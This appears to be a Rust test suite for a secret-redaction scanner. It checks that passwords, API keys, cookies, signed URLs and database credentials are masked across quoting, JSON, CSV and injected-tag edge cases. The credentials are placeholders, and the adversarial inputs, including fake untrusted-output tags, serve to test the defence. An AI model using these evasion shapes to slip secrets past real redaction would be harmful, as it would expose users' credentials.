fn a_token_found_once_is_masked_wherever_else_it_is_written() {
    let token = "Zq7Lm2Xa4Kp9Wp3Nd8Hy6";
    let text = format!("api_key={token} and again {token}");
    for shown in [safe(&text), readable(&text)] {
        assert!(!leaks(&shown, token), "{shown}");
    }
}

/// A short password is often an ordinary word, which the rest of the text keeps.
#[test]
fn a_short_database_password_is_masked_only_in_its_uri() {
    let text = "psql postgres://app:S3cr3t-Pa55@db.internal/prod && echo S3cr3t-Pa55";
    assert_eq!(
        readable(text),
        "psql postgres://app:[REDACTED:SEC-DATABASE-URI]@db.internal/prod && echo S3cr3t-Pa55"
    );
}

#[test]
fn a_mask_in_one_json_string_changes_no_other() {
    for first in ["see Cookie: sid=9Qm2Lx7aa", "password='9Qm2Lx7aa"] {
        let text = serde_json::json!({ "a": first, "b": "keep;this=as is' too" }).to_string();
        let shown = safe(&text);
        assert!(!leaks(&shown, "9Qm2Lx7aa"), "{shown}");
        assert!(shown.contains(r#""b":"keep;this=as is' too""#), "{shown}");
    }
}

#[test]
fn safe_mode_takes_a_whole_signed_query() {
    let url = "https://a.example.net/c?sv=2024-01-01&sr=b&sig=Kq7Zp2Lm9Xa4Wp3Nd8Hy6Tb1Qz5&n=1";
    let shown = safe(url);
    assert!(!shown.contains("sr=b"), "{shown}");
}

#[test]
fn text_written_against_a_closing_quote_is_part_of_the_value() {
    assert_gone(r#"PASSWORD="two"Zq7Lm2Xa4Kp9 next"#, &["Zq7Lm2Xa4Kp9"]);
}

/// Lines where an apostrophe or a cut-off string leaves an odd number of quotes before a
/// credential: the quote after its name still opens a value.
const AFTER_AN_ODD_QUOTE: [&str; 8] = [
    "Couldn't log in with password='?Zq7Lm2Xa4Kp9' (401)",
    "2026-12-01 ERROR user's login failed password='.Zq7Lm2Xa4Kp9'",
    "it's in config: api_key: '+Zq7Lm2Xa4Kp9'",
    r#"const cfg = {note: "it's", password: '.Zq7Lm2Xa4Kp9'};"#,
    r#"ne of the message", "password": "?Zq7Lm2Xa4Kp9", "email": "a@b"#,
    r#"ne of the message","client_secret":"=Zq7Lm2Xa4Kp9","x":1"#,
    "Bob's env: PASSWORD='.Zq7Lm2Xa4Kp9' ./run.sh",
    "it's password:':Zq7Lm2Xa4Kp9'",
];

#[test]
fn an_odd_quote_earlier_on_the_line_hides_nothing_from_safe_mode() {
    for text in AFTER_AN_ODD_QUOTE {
        assert_gone(text, &["Zq7Lm2Xa4Kp9"]);
        let csv = SecretScanner::new()
            .redact_safe_csv(&format!("1,\"{}\",2\n", text.replace('"', "\"\"")))
            .0;
        assert!(!leaks(&csv, "Zq7Lm2Xa4Kp9"), "{csv}");
    }
}

/// Only a pair of markers divides a text; a lone or a one-line tag, which a page can write,
/// shields nothing.
#[test]
fn a_tag_that_frames_nothing_divides_no_mask() {
    for text in [
        "Cookie: a=<untrusted_mcp_output_a>; sid=Zq7Lm2Xa4Kp9",
        "Cookie: a=</untrusted_data nonce=\"a\">; sid=Zq7Lm2Xa4Kp9",
        "Cookie: a=<untrusted_mcp_output_a></untrusted_mcp_output_a>; sid=Zq7Lm2Xa4Kp9",
        "Cookie: a=<untrusted_data nonce=\"a\">; sid=Zq7Lm2Xa4Kp9\n</untrusted_data nonce=\"b\">",
        "password=<untrusted_mcp_output_a>Zq7Lm2Xa4Kp9",
        "postgres://u:<untrusted_mcp_output_a>Zq7Lm2Xa4Kp9@db.internal/x",
    ] {
        assert_gone(text, &["Zq7Lm2Xa4Kp9"]);
    }
}

/// Text that may stand on a line before a credential.
const PREFIXES: &[&str] = &[
    "'",
    "\"",
    "`",
    "\\",
    "can't ",
    "O'Brien ",
    "\"it's\" ",
    "(",
    ")",
    "[",
    "]",
    "{",
    "}",
    "<",
    ">",
    ",",
    ";",
    ":",
    "=",
    "&",
    "?",
    " ",
    "ne of the message\", ",
    "\"email\": \"a@b\", ",
    "{\"note\": \"",
    "\", \"",
    "log ",
    "password=\"",
    "api_key: '",
    "\"password\": \"",
    "Cookie: ",
    "-H 'Authorization: ",
];

/// A credential's name, what follows it and the quote that opens its value.
const FIELDS: &[(&str, char)] = &[
    ("password='", '\''),
    ("password=\"", '"'),
    ("PASSWORD='", '\''),
    ("api_key: '", '\''),
    ("password: \"", '"'),
    ("client_secret = '", '\''),
    ("password=>'", '\''),
    ("password:'", '\''),
    ("\"password\": \"", '"'),
    ("\"client_secret\":\"", '"'),
    ("'token': '", '\''),
    ("x-api-key: \"", '"'),
    ("Cookie: sid=\"", '"'),
    ("Authorization: '", '\''),
];

proptest! {
    #![proptest_config(ProptestConfig::with_cases(3_000))]

    #[test]
    fn a_quoted_credential_never_survives_safe_mode(
        prefix in proptest::collection::vec(proptest::sample::select(PREFIXES), 0..6),
        field in proptest::sample::select(FIELDS),
        first in "[ -~]",
        after in proptest::sample::select(&["", " (401)", ", \"x\":1", "};", " ./run.sh"][..]),
    ) {
        let (open, quote) = field;
        let secret = format!("{first}Zq7Lm2Xa4Kp9");
        let text = format!("{}{open}{secret}{quote}{after}", prefix.concat());
        let shown = safe(&text);
        prop_assert!(!leaks(&shown, &secret), "{:?} -> {:?}", text, shown);
        prop_assert_eq!(&safe(&shown), &shown, "{:?}", text);
    }
}

/// Each mask here takes the space that ended the field before it.
#[test]
fn a_chain_of_fields_is_masked_in_one_pass() {
    let text =
        "\"password=Bearer sid=\"type\":\"service_account\"basic sid=\"type\":\"service_account\"";
    let once = safe(text);
    assert_eq!(safe(&once), once);
}

#[test]
fn an_indented_header_line_inside_a_json_string_takes_only_its_line() {
    for indent in ["", "    ", "\t", " \t "] {
        let body = serde_json::json!({
            "code": format!("def f(r):\n{indent}cookie = r.cookies.get(name)\n{indent}return ok")
        })
        .to_string();
        let shown = safe(&body);
        assert!(!shown.contains("cookies.get"), "{shown}");
        assert!(shown.contains("return ok"), "{body} -> {shown}");
    }
}

#[test]
fn a_header_value_that_only_names_a_scheme_is_no_secret() {
    for text in [
        "Authorization: Bearer",
        "Authorization: Basic",
        "Proxy-Authorization: Digest",
        "The endpoint requires an Authorization: Bearer",
    ] {
        assert_eq!(safe(text), text);
    }
}
